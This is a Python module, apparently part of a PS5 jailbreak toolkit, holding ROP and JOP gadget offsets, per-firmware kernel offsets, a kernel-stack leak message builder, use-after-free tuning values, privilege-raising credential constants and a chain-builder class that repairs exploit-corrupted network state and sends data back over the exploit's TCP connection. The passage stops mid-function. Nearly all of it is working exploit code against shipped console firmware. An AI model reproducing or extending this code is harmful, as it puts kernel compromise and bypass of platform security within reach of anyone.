"""ROP chain builder, constants, and utilities for PS5 stage3 payloads."""
import struct

# ═══════════════════════════════════════════════════════════════════
# ROP Gadgets — LC-relative (libSceLibcInternal)
# ═══════════════════════════════════════════════════════════════════
LC_POP_RDI   = 0x33CA2
LC_POP_RSI   = 0x3B109
LC_POP_RDX   = 0x5A7C3
LC_POP_RAX   = 0x463CE
LC_POP_RCX   = 0x468F3
LC_PIVOT     = 0x39B42   # mov rsp,[rdi+0x38]; pop rdi; ret
LC_STORE     = 0x18267   # mov [rdi], rax; ret
LC_RET       = 0x33CA3   # bare ret

LC_LOAD_RDI    = 0x360F0  # mov rax, [rdi]; ret — indirect load!
LC_POP_RBX_R14 = 0x3B107  # pop rbx; pop r14; ret — for JOP R8 control
LC_ADD_RAX_RDI = 0x409F8  # add rax, rdi; ret
LC_CALL_RAX    = 0x51     # call rax
LC_JMP_RAX     = 0x92     # jmp rax

# ═══════════════════════════════════════════════════════════════════
# Syscall wrappers — LK-relative (libkernel_sys.sprx)
# ═══════════════════════════════════════════════════════════════════
# sysctlbyname at LK+0x12260: takes 5 args (name, old, oldlenp, new, newlen)
# Internally sets R8=R14(new) and R9=RBX(newlen) from callee-saved regs
# before calling sysctl — survives intervening syscalls!
# R8 (5th arg, newlen) comes from kernel's leftover R8 (usually a large ptr → ≥4)
LK_SYSCTLBYNAME = 0x12260

LK = {
    'read':              0x0430,
    'write':             0x0450,
    'close':             0x0490,
    'getpid':            0x05B0,
    'sendmsg':           0x0690,
    'recvfrom':          0x06D0,
    'fcntl':             0x0B50,
    'socket':            0x0BD0,
    'connect':           0x0BF0,
    'setsockopt':        0x0CB0,
    'socketpair':        0x0F30,
    'sysctl':            0x1170,
    'mmap':              0x1FB0,
    'pipe2':             0x34F0,
    'aio_submit_cmd':    0x32B0,
    'aio_multi_wait':    0x31F0,
    'aio_multi_poll':    0x3210,
    'aio_multi_cancel':  0x3250,
    'aio_multi_delete':  0x31D0,
    # Higher-level wrappers that handle R8 (5th arg) internally:
    # sceKernelAioSubmitReadMultiCommands(reqs, nreqs, priority, ids_out)
    #   calls aio_submit_cmd(0x1001, reqs, nreqs, priority, ids_out)
    #   RCX → R8 for ids_out
    'aio_submit_rm':     0x17620,
    # sceKernelAioMultiWaitSingle(id_value, outs, timeout_ptr)
    #   calls aio_multi_wait(&stack_id, 1, outs, 0, timeout_ptr)
    #   RDX → R8 for timeout_ptr
    'aio_wait_single':   0x17430,
    # sceKernelAioSubmitReadCommands(reqs, nreqs, priority, ids_out)
    #   calls aio_submit_cmd(1, reqs, nreqs, priority, ids_out)
    'aio_submit_read':   0x175E0,
    # sysctlbyname(name, old, oldlenp, newp, newlen) — 5 args
    # Wrapper at 0x12260 in libkernel_sys: saves RCX→R14(newp), R8→RBX(newlen)
    # then calls __sysctlbyname with strlen(name) + rearranged args.
    # For reads: newp=RCX=0 → kernel ignores R8/newlen.
    # For writes: R8=stale but ≥4 (kernel ptr residue) → sufficient.
    # NOTE: 0x13C60 is from libkernel_web (wobkot) — WRONG for libkernel_sys!
    'sysctlbyname':      0x12260,
    # __sysctl(mib, miblen, old, oldlen, new, newlen) — 6 args (raw syscall stub)
    # R8=new, R9=newlen.  Reads: R8=0 ignored when old!=NULL.
    '__sysctl':          0x1170,
    'mmap':              0x1FB0,
    'jitshm_create':     0x2370,
    'jitshm_alias':      0x2390,
    # JOP entry into aio_wait_single, past mov esi,1 / mov rdi,r15.
    # Code at 0x17468: mov rdx,r14; mov r8,rbx; xor ecx,ecx; call multi_wait
    # Caller sets: RDI=ids, RSI=nids via pop; RBX=timeout, R14=states via pop_rbx_r14.
    'aio_wait_jop':      0x17468,
}

# LK-relative gadget: pop rbx; pop r14; ret (for JOP R8 control)
LK_POP_RBX_R14 = 0x2F3DF

# N-relative (libSceNet PLT)
N_SENDNOTIF  = 0x17140
N_PLT_USLEEP = 0x31910
N_PLT_IOCTL  = 0x317D0
N_PLT_SOCKETEX = 0x316F0
N_PLT_BIND   = 0x31700
N_PLT_LISTEN = 0x31710
N_PLT_ACCEPT = 0x31720
N_PLT_READ   = 0x31850
N_PLT_MEMCPY = 0x31690
N_PLT_PTHREAD_CREATE = 0x318C0
N_PLT_PTHREAD_JOIN   = 0x31900

N_SET_SYSCTL = 0x2D070   # SetNetworkSysctlVariable(char *name, uint value) — 2 args!
N_GET_SYSCTL = 0x2D430   # PrintNetworkSysctlVariable(char *name, uint *type, void **pValue) — 3 args!

# LK-relative: sceKernelDlsym(int handle, const char *nid, void **addr_out)
LK_KERNEL_DLSYM = 0x36900

# N-relative: stage2 stores TCP conn_fd here
N_OFF_CONN_FD   = 0x49170 + 0x1000

# N-relative: timer_mgr structure (corrupted by stage2 heap unlink)
N_OFF_TMR6      = 0x65228  # timer_mgr struct base
N_OFF_TMR6_HEAD = 0x65230  # timer_mgr head pointer (+8 from base)

# ═══════════════════════════════════════════════════════════════════
# Kernel structure offsets (universal across PS5 FW)
# ═══════════════════════════════════════════════════════════════════
PROC_P_UCRED   = 0x40;  PROC_P_FD     = 0x48
PROC_P_PID     = 0xBC;  PROC_P_VMSPACE = 0x200
PROC_P_DYNLIB  = 0x3E8; FILEDESCENT_SZ = 0x30
FDT_OFILES     = 0x08;  PIPEBUF_SZ     = 0x18
PIPEBUF_BUFFER = 0x10;  VME_PROT       = 0x64
VME_START      = 0x20;  VME_END        = 0x28
VME_LEFT       = 0x10;  VME_RIGHT      = 0x18

UCRED_CR_UID       = 0x04;  UCRED_CR_RUID      = 0x08
UCRED_CR_SVUID     = 0x0C;  UCRED_CR_NGROUPS   = 0x10
UCRED_CR_RGID      = 0x14;  UCRED_CR_SVGID     = 0x18
UCRED_CR_PRISON    = 0x30;  UCRED_CR_SCEAUTHID = 0x58
UCRED_CR_SCECAPS1  = 0x60;  UCRED_CR_SCECAPS0  = 0x68
UCRED_CR_SCEATTR0  = 0x83

OID_KIND = 0x1C; OID_ARG1 = 0x20; OID_ENABLED = 0x58

AF_ROUTE = 17; AF_INET = 2; AF_UNIX = 1
SOCK_RAW = 3; SOCK_STREAM = 1; SOCK_DGRAM = 2
RTM_VERSION = 5; RTM_GET = 4
RTA_DST = 0x01; RTA_AUTHOR = 0x40
FIONBIO = 0x8004667E; PAGE_SIZE = 0x4000

JB_AUTHID = 0x4800000010000011  # NKWebProcess authid — has JIT entitlement
JB_CAPS   = 0xFFFFFFFFFFFFFFFF
JB_ATTR   = 0x80

# ═══════════════════════════════════════════════════════════════════
# AIO constants
# ═══════════════════════════════════════════════════════════════════
AIO_REQ_SIZE = 0x28  # sizeof(SceKernelAioRWRequest)
AIO_WAITER_ENTRY = 0x38  # sizeof per-entry waiter node in kernel
BATCH_SPRAY_COUNT = 256  # wobkot-style: 256 entries in one aio_submit_read call
UAF_NREQS = 10    # targets(4) + 6 buffer = 10; extra entries prevent edge instability

# ═══════════════════════════════════════════════════════════════════
# Firmware-specific kernel offsets
# ═══════════════════════════════════════════════════════════════════
KERNEL_OFFSETS = {
    '3.00':  {'rtmsg2_ret': 0xa1ab8a, 'cpus': 0x256d710, 'ntpadj': 0x186e9f8, 'allproc': 0x333dc58},
    '3.10':  {'rtmsg2_ret': 0xa1abca, 'cpus': 0x256d710, 'ntpadj': 0x186e9f8, 'allproc': 0x333dc58},
    '3.20':  {'rtmsg2_ret': 0xa1b08a, 'cpus': 0x256d710, 'ntpadj': 0x186e9f8, 'allproc': 0x333dc58},
    '4.00':  {'rtmsg2_ret': 0xa48c47, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '4.02':  {'rtmsg2_ret': 0xa48c97, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '4.03':  {'rtmsg2_ret': 0xa48d27, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '4.50':  {'rtmsg2_ret': 0xa48ed7, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '4.51':  {'rtmsg2_ret': 0xa49307, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '5.00':  {'rtmsg2_ret': 0xa7884f, 'cpus': 0x273c6e0, 'ntpadj': 0x1a3efb8, 'allproc': 0x355dd00},
    '5.10':  {'rtmsg2_ret': 0xa78a9f, 'cpus': 0x273c6e0, 'ntpadj': 0x1a3efb8, 'allproc': 0x355dd00},
    '5.50':  {'rtmsg2_ret': 0xa7988f, 'cpus': 0x273c820, 'ntpadj': 0x1a3efb8, 'allproc': 0x355dd00},
    '6.00':  {'rtmsg2_ret': 0xa9e7a0, 'cpus': 0x277e4c0, 'ntpadj': 0x1a7f478, 'allproc': 0x34c9d20},
    '6.02':  {'rtmsg2_ret': 0xa9e780, 'cpus': 0x277e4c0, 'ntpadj': 0x1a7f478, 'allproc': 0x34c9d20},
    '6.50':  {'rtmsg2_ret': 0xa9eef0, 'cpus': 0x277e4c0, 'ntpadj': 0x1a7f478, 'allproc': 0x34c9d20},
    '7.00':  {'rtmsg2_ret': 0xa83731, 'cpus': 0x27706c0, 'ntpadj': 0x1a6fe18, 'allproc': 0x34a9d50},
    '7.20':  {'rtmsg2_ret': 0xa83b81, 'cpus': 0x2770780, 'ntpadj': 0x1a6fed8, 'allproc': 0x34a9d50},
    '7.40':  {'rtmsg2_ret': 0xa83b81, 'cpus': 0x2770780, 'ntpadj': 0x1a6fed8, 'allproc': 0x34a9d50},
    '7.60':  {'rtmsg2_ret': 0xa84191, 'cpus': 0x2770800, 'ntpadj': 0x1a6fed8, 'allproc': 0x34a9d50},
    '8.00':  {'rtmsg2_ret': 0xa9cac5, 'cpus': 0x27914e0, 'ntpadj': 0x1a8ff48, 'allproc': 0x34e5d50},
    '8.20':  {'rtmsg2_ret': 0xa9dec5, 'cpus': 0x27913a0, 'ntpadj': 0x1a8ff48, 'allproc': 0x34e5d50},
    '8.40':  {'rtmsg2_ret': 0xa9e155, 'cpus': 0x27913a0, 'ntpadj': 0x1a8ff48, 'allproc': 0x34e5d50},
    '8.60':  {'rtmsg2_ret': 0xa9e3d5, 'cpus': 0x27913a0, 'ntpadj': 0x1a8ff48, 'allproc': 0x34e5d50},
    '9.00':  {'rtmsg2_ret': 0xac1451, 'cpus': 0x2787ab0, 'ntpadj': 0x1a588e8, 'allproc': 0x33f5d50},
    '9.20':  {'rtmsg2_ret': 0xac1471, 'cpus': 0x2787ab0, 'ntpadj': 0x1a588e8, 'allproc': 0x33f5d50},
    '9.40':  {'rtmsg2_ret': 0xac19e1, 'cpus': 0x2787ab0, 'ntpadj': 0x1a588e8, 'allproc': 0x33f5d50},
    '9.60':  {'rtmsg2_ret': 0xac1bc1, 'cpus': 0x2787ab0, 'ntpadj': 0x1a588e8, 'allproc': 0x33f5d50},
    '10.00': {'rtmsg2_ret': 0xadf87f, 'cpus': 0x27a8130, 'ntpadj': 0x1a78978, 'allproc': 0x3425d70},
    '10.20': {'rtmsg2_ret': 0xadfa9f, 'cpus': 0x27a8130, 'ntpadj': 0x1a78978, 'allproc': 0x3425d70},
    '10.60': {'rtmsg2_ret': 0xadfa7f, 'cpus': 0x27a8130, 'ntpadj': 0x1a78978, 'allproc': 0x3425d70},
    '11.00': {'rtmsg2_ret': 0xb52b61, 'cpus': 0x2929e50, 'ntpadj': 0x1af9f18, 'allproc': 0x35a5d70},
    '11.40': {'rtmsg2_ret': 0xb53751, 'cpus': 0x2929e90, 'ntpadj': 0x1af9f38, 'allproc': 0x35a5d70},
    '11.60': {'rtmsg2_ret': 0xb53301, 'cpus': 0x2929ed0, 'ntpadj': 0x1af9f38, 'allproc': 0x35a5d70},
    '12.00': {'rtmsg2_ret': 0xb6ec71, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '12.20': {'rtmsg2_ret': 0xb6eaf1, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '12.60': {'rtmsg2_ret': 0xb6eb51, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '13.00': {'rtmsg2_ret': 0xad8582, 'cpus': 0x28bec80, 'ntpadj': 0x1a8ba78, 'allproc': 0x3575e00},
    '13.20': {'rtmsg2_ret': 0xad8790, 'cpus': 0x28bec80, 'ntpadj': 0x1a8ba78, 'allproc': 0x3575e00, 'proc0': 0x3574e78},
    '13.40': {'rtmsg2_ret': 0xad8aa0, 'cpus': 0x28bee80, 'ntpadj': 0x1a8bab8, 'allproc': 0x3579e80},
    '13.60': {'rtmsg2_ret': 0xae2da0, 'cpus': 0x28cef60, 'ntpadj': 0x1a9bab8, 'allproc': 0x3589e80},
}

# ═══════════════════════════════════════════════════════════════════
# Relapse (AIO multi-wait mode-0 UAF) kernel offsets
# Source: wobkot relapse offsets/*.js (window.KRW blocks)
# ═══════════════════════════════════════════════════════════════════
RELAPSE_OFFSETS = {
    '13.20': {
        'oid_original_kind': 0x80048002, 'oid_writable_kind': 0x7F048002,
        'oid_a': {'kind': 0x028BEC9C, 'kindByte3': 0x028BEC9F, 'arg1': 0x028BECA0,
                  'arg1Byte1': 0x028BECA1, 'arg1Value': 0x028BEC78, 'deadSink': 0x028BECA8},
        'oid_b': {'kind': 0x028BEB74, 'kindByte3': 0x028BEB77, 'arg1': 0x028BEB78,
                  'arg1Value': 0x028BEA90, 'visible': 0x028BEBB0},
        'oid_c': {'kind': 0x02BE196C, 'arg1': 0x02BE1970, 'arg1Value': 0x03D5E73C, 'mib': [9, 8]},
        'walk_counter': 0x03D5E738, 'walk_counter_mib': [9, 7],
        'node_mutex': 0x01A8BA78,
        'rodata_probe': 0x01367C97, 'rodata_text': b'_aio_submit_cmd\x00',
        'rootvnode': 0x03DE3510, 'security_flags': 0x01A49064,
        'proc_aio_info': 0x0C48,
        'aio_group': {'num': 0x00, 'state': 0x08, 'waiters': 0x50},
        'aio_id_table': {'pages': 0x220, 'slot_stride': 0x30, 'entry_type': 0x160},
        'pipe': {'count': 0x00, 'in_': 0x04, 'out': 0x08, 'size': 0x0C,
                 'buffer': 0x10, 'pair': 0xE8, 'default_size': 0x4000},
        'filedesc': {'files': 0x00, 'cdir': 0x08, 'rdir': 0x10, 'jdir': 0x18},
        'fdt': {'nfiles': 0x00, 'ofiles': 0x08, 'stride': 0x30, 'data': 0x00},
        'dynlib': {'syscall_start': 0xF0, 'syscall_end': 0xF8, 'status': 0x140,
                   'eboot': 0x00, 'segments': 0x40, 'seg_addr': 0x08, 'seg_size': 0x10},
    },
    '13.40': {
        'oid_original_kind': 0x80048002, 'oid_writable_kind': 0x7F048002,
        'oid_a': {'kind': 0x028BEE9C, 'kindByte3': 0x028BEE9F, 'arg1': 0x028BEEA0,
                  'arg1Byte1': 0x028BEEA1, 'arg1Value': 0x028BEE78, 'deadSink': 0x028BEEA8},
        'oid_b': {'kind': 0x028BED74, 'kindByte3': 0x028BED77, 'arg1': 0x028BED78,
                  'arg1Value': 0x028BEC90, 'visible': 0x028BEDB0},
        'oid_c': {'kind': 0x02BE1B6C, 'arg1': 0x02BE1B70, 'arg1Value': 0x03D6273C, 'mib': [9, 8]},
        'walk_counter': 0x03D62738, 'walk_counter_mib': [9, 7],
        'node_mutex': 0x01A8BAB8,
        'rodata_probe': 0x01367A24, 'rodata_text': b'_aio_submit_cmd\x00',
        'rootvnode': 0x03DE7510, 'security_flags': 0x01A49064,
        'proc_aio_info': 0x0C48,
        'aio_group': {'num': 0x00, 'state': 0x08, 'waiters': 0x50},
        'aio_id_table': {'pages': 0x220, 'slot_stride': 0x30, 'entry_type': 0x160},
        'pipe': {'count': 0x00, 'in_': 0x04, 'out': 0x08, 'size': 0x0C,
                 'buffer': 0x10, 'pair': 0xE8, 'default_size': 0x4000},
        'filedesc': {'files': 0x00, 'cdir': 0x08, 'rdir': 0x10, 'jdir': 0x18},
        'fdt': {'nfiles': 0x00, 'ofiles': 0x08, 'stride': 0x30, 'data': 0x00},
        'dynlib': {'syscall_start': 0xF0, 'syscall_end': 0xF8, 'status': 0x140,
                   'eboot': 0x00, 'segments': 0x40, 'seg_addr': 0x08, 'seg_size': 0x10},
    },
}

# Relapse tuning (matches wobkot/BD-JB defaults)
RELAPSE_TUNE = {
    'waiters': 10,
    'requests': 13,
    'churn_before': 32,
    'churn_after': 256,
    'sprays': 64,
    'worker_blockers': 24,
    'wait_timeout_us': 10000,
}


# ═══════════════════════════════════════════════════════════════════
# Helpers
# ═══════════════════════════════════════════════════════════════════

def pk(v):
    return struct.pack('<Q', v & 0xFFFFFFFFFFFFFFFF)


def wrap(chain, base_addr):
    """[+0x38]=new_rsp(base+0x48), [+0x48]=dummy, [+0x50+]=chain."""
    hdr = bytearray(0x50)
    struct.pack_into('<Q', hdr, 0x38, base_addr + 0x48)
    return bytes(hdr) + chain


def build_rtm_get():
    """Build RTM_GET message for KASLR leak.

    sizeof(rt_msghdr) = 0x98 on PS5 (FreeBSD x86_64).
    DST at +0x98: oversized sin_len=0x58 → kernel copies extra stack bytes.
    AUTHOR at +0xF0: sin_len=0xFF → 255 bytes of kernel stack leaked.
    Total: 0x1EF bytes.
    """
    m = bytearray(0x1EF)
    # rt_msghdr
    struct.pack_into('<H', m, 0x00, 0x98)   # rtm_msglen (updated below)
    m[0x02] = RTM_VERSION                     # rtm_version = 5
    m[0x03] = RTM_GET                         # rtm_type = 4
    struct.pack_into('<i', m, 0x0C, RTA_DST | RTA_AUTHOR)  # rtm_addrs = 0x41
    struct.pack_into('<i', m, 0x14, 0x1234)  # rtm_seq

    # DST sockaddr_in at +0x98 (right after rt_msghdr)
    m[0x98] = 0x58                            # sin_len = 0x58 (oversized!)
    m[0x99] = AF_INET                         # sin_family = 2
    struct.pack_into('<I', m, 0x9C, 0x0100007F)  # sin_addr = 127.0.0.1

    # Update rtm_msglen after DST
    struct.pack_into('<H', m, 0x00, 0x98 + 0x58)  # = 0xF0

    # AUTHOR sockaddr at +0xF0
    m[0xF0] = 0xFF                            # sin_len = 0xFF (oversized!)
    m[0xF1] = 28                               # sin_family = AF_INET6

    # Final rtm_msglen
    struct.pack_into('<H', m, 0x00, 0x98 + 0x58 + 0xFF)  # = 0x1EF

    return bytes(m)


def _build_aio_reqs(count, fd=0xFFFFFFFF, nbyte=0, buf_addr=0, result_addr=0):
    """Build an array of SceKernelAioRWRequest structures."""
    data = bytearray(count * AIO_REQ_SIZE)
    for i in range(count):
        off = i * AIO_REQ_SIZE
        struct.pack_into('<Q', data, off + 0x00, 0)          # offset
        struct.pack_into('<Q', data, off + 0x08, nbyte)      # nbyte
        struct.pack_into('<Q', data, off + 0x10, buf_addr)   # buf
        struct.pack_into('<Q', data, off + 0x18, result_addr) # result
        struct.pack_into('<i', data, off + 0x20, fd if fd < 0x80000000 else fd - 0x100000000)
    return bytes(data)


# ═══════════════════════════════════════════════════════════════════
# ROP chain builder
# ═══════════════════════════════════════════════════════════════════

class Rop:
    def __init__(self, N, LC, LK_base, base_addr):
        self.N, self.LC, self.LK_base = N, LC, LK_base
        self.base = base_addr
        self.buf = bytearray()
        self._links = []
        self._has_ending = False

    def pos(self): return len(self.buf)
    def addr(self, off): return self.base + off
    def _lc(self, o): return self.LC + o
    def _lk(self, name): return self.LK_base + LK[name]
    def _n(self, o): return self.N + o

    def qw(self, v): self.buf += pk(v)
    def nop(self): self.qw(self._lc(LC_RET))
    def pop_rdi(self, v): self.qw(self._lc(LC_POP_RDI)); self.qw(v)
    def pop_rsi(self, v): self.qw(self._lc(LC_POP_RSI)); self.qw(v)
    def pop_rdx(self, v): self.qw(self._lc(LC_POP_RDX)); self.qw(v)
    def pop_rcx(self, v): self.qw(self._lc(LC_POP_RCX)); self.qw(v)
    def pop_rax(self, v): self.qw(self._lc(LC_POP_RAX)); self.qw(v)
    def store(self): self.qw(self._lc(LC_STORE))
    def pivot(self): self.qw(self._lc(LC_PIVOT))

    def call_lk(self, name): self.qw(self._lk(name))
    def call_n(self, off): self.qw(self._n(off))

    def align(self):
        """Add NOP if needed so the NEXT function call lands at an odd index.
        Call this before starting a pop_rdi/rsi/rdx/rcx + call sequence.
        Any number of 2-entry pops followed by a 1-entry call preserves parity."""
        if (self.pos() // 8) % 2 == 0:
            self.nop()

    def notif(self, addr): self.align(); self.pop_rdi(addr); self.call_n(N_SENDNOTIF)
    def notif_slot(self):
        """Emit a patchable notification. Returns the slot offset to patch
        with r.set(slot, r.addr(msg_data_off)). Align is done first."""
        self.align()
        slot = self.pos() + 8
        self.pop_rdi(0)
        self.call_n(N_SENDNOTIF)
        return slot
    def sleep(self, us): self.align(); self.pop_rdi(us); self.call_n(N_PLT_USLEEP)

    def phase0(self):
        """Standard chain startup: pipe2 x2 + full net state repair."""
        self.pop_rdi(0); self.pop_rsi(0); self.call_lk('pipe2')
        self.pop_rdi(0); self.pop_rsi(0); self.call_lk('pipe2')
        self.repair_net_state()

    def repair_timer_mgr(self):
        """Null out the timer_mgr head pointer corrupted by the exploit's heap unlink.
        Call after PHASE0 so subsequent timer ticks don't follow a dangling pointer."""
        self.pop_rax(0)
        self.pop_rdi(self.N + N_OFF_TMR6_HEAD)
        self.store()

    def repair_net_state(self):
        """Full repair of libSceNet data section after DHCPv6 exploit.

        Fixes all corruption from the exploit's exchanges:
          - timer_mgr_head (N+0x65230): zeroed (dangling timer chain)
          - data_start (N+0x49160): restored to N+0x49170
          - session_list_head (N+0x65218,0x65220): zeroed (dangling fake session)
          - BSS unlink artifacts (N+0x50008,0x50010): zeroed
          - NetPool free list (pool+0x10,0x18): zeroed (DNS overflow inserted
            fake chunk into free list → corrupts allocator → libssl2 OOM)"""
        N = self.N
        LOAD = self.LC + LC_LOAD_RDI

        # Zero: timer_mgr, session_list, BSS artifacts, ALL DHCPv6 globals
        self.pop_rax(0)
        self.pop_rdi(N + N_OFF_TMR6_HEAD);  self.store()
        self.pop_rdi(N + 0x65238);          self.store()  # timer free_head
        self.pop_rdi(N + 0x65240);          self.store()  # timer free_tail
        self.pop_rdi(N + 0x65218);          self.store()  # session_list.next
        self.pop_rdi(N + 0x65220);          self.store()  # session_list.prev
        self.pop_rdi(N + 0x50008);          self.store()  # BSS unlink artifact
        self.pop_rdi(N + 0x50010);          self.store()  # BSS unlink artifact
        # Zero DHCPv6 globals: fds, thread, memory, state flags
        for off in range(0x65218, 0x65270, 8):
            self.pop_rdi(N + off);          self.store()
        # Restore data_start to correct buffer base
        self.pop_rax(N + 0x49170)
        self.pop_rdi(N + 0x49160)
        self.store()
        # Release sceNetSync(3) — the DHCPv6 thread holds this lock.
        # Unlock mutex, then signal so the next waiter can proceed.
        # sync_obj = *(N+0x40018)
        self.pop_rdi(N + 0x40018)
        self.qw(LOAD)                       # RAX = sync_obj ptr
        unlock_slot = self.pos() + 8
        self.pop_rdi(0)
        self.store()                         # save for unlock
        # Unlock mutex (sync_obj + 0x00 = mutex)
        self.align()
        self.set(unlock_slot, self.addr(self.pos() + 8))
        self.pop_rdi(0)                      # patched to sync_obj
        self.qw(N + 0x31990)                 # PLT_scePthreadMutexUnlock
        # Signal: sceNetSyncSignal(sync_id=3, value=1)
        # This sets signal value and broadcasts condvar.
        self.align()
        self.pop_rdi(N + 0x40018)
        self.qw(LOAD)                       # RAX = sync_obj
        sig_slot = self.pos() + 8
        self.pop_rdi(0)
        self.store()
        self.align()
        self.set(sig_slot, self.addr(self.pos() + 8))
        self.pop_rdi(0)                      # patched to sync_obj
        self.pop_rsi(1)                      # signal value = 1
        self.qw(N + 0x1DD0)                  # sceNetSyncSignal(sync_obj, 1)

    def call5_lk(self, name, a1, a2, a3, a4):
        """Call a 5-arg LK function.  5th arg (R8) is stale — OK for
        sysctlbyname writes (R8 ≥ 4) and aio_multi_wait mode 0 (unused)."""
        self.pop_rdi(a1); self.pop_rsi(a2); self.pop_rdx(a3); self.pop_rcx(a4)
        self.call_lk(name)

    def sysctlbyname_read(self, name_addr, out_addr, lenp_addr):
        """sysctlbyname(name, out, &len, NULL, 0) — read a sysctl value."""
        self.align()
        self.call5_lk('sysctlbyname', name_addr, out_addr, lenp_addr, 0)

    def sysctlbyname_write(self, name_addr, val_addr):
        """sysctlbyname(name, 0, 0, &val, 4) — write a sysctl int.
        R8=newlen must be 4 (sizeof(int)). Set via JOP."""
        LK_MOV_R8_RBX_CALL_R14 = 0x2BEBE
        self.align()
        self.qw(self.LK_base + LK_POP_RBX_R14)
        self.qw(4)                            # rbx = 4 → R8 = newlen
        self.qw(self._lc(LC_POP_RDI))        # r14 = trash eater
        self.qw(self.LK_base + LK_MOV_R8_RBX_CALL_R14)
        self.pop_rdi(name_addr); self.pop_rsi(0)
        self.pop_rdx(0); self.pop_rcx(val_addr)
        self.call_lk('sysctlbyname')

    def sysctl_read(self, mib_addr, miblen, out_addr, lenp_addr):
        """__sysctl(mib, len, out, &outlen, NULL, 0).
        R8/R9 are stale but ignored since newp(RCX)=0."""
        self.align()
        self.pop_rdi(mib_addr); self.pop_rsi(miblen)
        self.pop_rdx(out_addr); self.pop_rcx(lenp_addr)
        self.call_lk('__sysctl')

    def ioctl_n(self, fd, request, arg):
        """ioctl(fd, request, arg) via libSceNet PLT — 3 args."""
        self.align()
        self.pop_rdi(fd); self.pop_rsi(request); self.pop_rdx(arg)
        self.call_n(N_PLT_IOCTL)

    def aio_multi_wait_mode0(self, ids_addr, nids, states_addr, timeout_addr):
        """Call aio_multi_wait(ids, nids, states, mode=0, timeout) via JOP.

        R8 (timeout) has no pop gadget. Uses a 4-step JOP:
        1. pop rbx=timeout, pop r14=pop_rdi_gadget (trash eater)
        2. mov r8,rbx; call r14 → sets R8, call eats its own return addr
        3. pop rax/rdi/rsi/rdx/rcx to set remaining regs
        4. mov r10,rcx; syscall; ret → raw aio_multi_wait
        """
        LK_MOV_R8_RBX_CALL_R14 = 0x2BEBE  # mov r8, rbx; call r14

        # Step 1: set RBX=timeout, R14=pop_rdi (to eat the call's return addr)
        self.align()
        self.qw(self.LK_base + LK_POP_RBX_R14)
        self.qw(timeout_addr)
        self.qw(self._lc(LC_POP_RDI))  # R14 = pop rdi; ret gadget

        # Step 2: mov r8, rbx; call r14
        # call pushes return addr, jumps to pop_rdi which pops it, returns here
        self.qw(self.LK_base + LK_MOV_R8_RBX_CALL_R14)

        # Step 3: set up syscall args (R8 preserved through pops)
        SYS_AIO_MULTI_WAIT = 0x297
        LK_CLEAN_SYSCALL = 0x3D7   # mov r10,rcx; syscall; ret (no jb error path)

        self.pop_rax(SYS_AIO_MULTI_WAIT)
        self.pop_rdi(ids_addr)
        self.pop_rsi(nids)
        self.pop_rdx(states_addr)
        self.pop_rcx(0)             # mode = 0 → R10

        # Step 4: clean syscall entry (mov r10,rcx; syscall; ret — no jb fallthrough)
        self.qw(self.LK_base + LK_CLEAN_SYSCALL)

    def halt(self):
        if (self.pos() // 8) % 2 == 0:
            self.nop()
        self.sleep(0x7FFFFFFF)
        self._has_ending = True

    def exit_thread(self):
        """Cleanly terminate the current thread via thr_exit(NULL).
        WARNING: crashes if the thread holds a lock — use exit_thread_clean()
        for the DHCPv6 timer thread which holds sceNetSync(3)."""
        SYS_THR_EXIT = 431
        SYSCALL_GADGET = 0x427  # mov r10,rcx; syscall; ret (in libkernel)
        if (self.pos() // 8) % 2 == 0:
            self.nop()
        self.pop_rax(SYS_THR_EXIT)
        self.pop_rdi(0)
        self.qw(self.LK_base + SYSCALL_GADGET)
        self._has_ending = True

    def exit_thread_clean(self):
        """Full DHCPv6 teardown + thread exit, enabling re-exploitation.

        Replicates sceNetAddrConfig6Stop's cleanup path:
          1. Close DHCPv6 socket (N+0x65248), RA socket (N+0x6524c), epoll (N+0x65250)
          2. Zero all DHCPv6 globals (0x65248-0x65268)
          3. SignalDhcp6EventLoop() — releases sceNetSync(3)
          4. sceNetThreadExit() — calls scePthreadExit(0)

        After this, sceNetAddrConfig6Start can reinitialize from scratch.
        NOTE: currently causes crash on "Test Internet Connection" — use halt=True instead."""
        LOAD = self.LC + LC_LOAD_RDI       # mov rax,[rdi]; ret
        N_SIGNAL_EVENTLOOP = 0x205d0
        N_THREAD_EXIT      = 0x1ba0

        # Close 3 fds: load fd from global, store into close's RDI, call close
        for fd_global in [0x65248, 0x6524c, 0x65250]:
            self.pop_rdi(self.N + fd_global)
            self.qw(LOAD)                   # RAX = fd value
            fd_slot = self.pos() + 8
            self.pop_rdi(0)
            self.store()                    # [fd_slot] = fd
            self.align()
            self.set(fd_slot, self.addr(self.pos() + 8))
            self.pop_rdi(0)                 # patched with fd
            self.call_lk('close')

        # Zero DHCPv6 globals: 0x65248 through 0x65270 (5 qwords)
        self.pop_rax(0)
        for off in [0x65248, 0x65250, 0x65258, 0x65260, 0x65268]:
            self.pop_rdi(self.N + off)
            self.store()

        # Release sync lock + exit thread
        self.align()
        self.call_n(N_SIGNAL_EVENTLOOP)
        self.align()
        self.call_n(N_THREAD_EXIT)
        self._has_ending = True

    def tcp_send(self, length):
        """Send `length` bytes to PC via the exploit's TCP connection.
        Returns the buf_slot offset — caller patches it with r.set(buf_slot, r.addr(data)).
        Call AFTER emitting all code that produces the data to send."""
        conn_fd_loc = self.N + N_OFF_CONN_FD
        self.align()
        _mcpy_dst = self.pos() + 8
        self.pop_rdi(0)
        self.pop_rsi(conn_fd_loc)
        self.pop_rdx(8)
        self.call_n(N_PLT_MEMCPY)

        _tcp_fd = self.target()
        self.pop_rdi(0)
        buf_slot = self.pos() + 8
        self.pop_rsi(0)               # → data buffer (caller patches)
        self.pop_rdx(length)
        self.call_lk('write')

        self.set(_mcpy_dst, self.addr(_tcp_fd))
        return buf_slot

    def reload_loop(self, dest, size=0x10000, conn_fd_loc=None, pre_sleep_us=0):
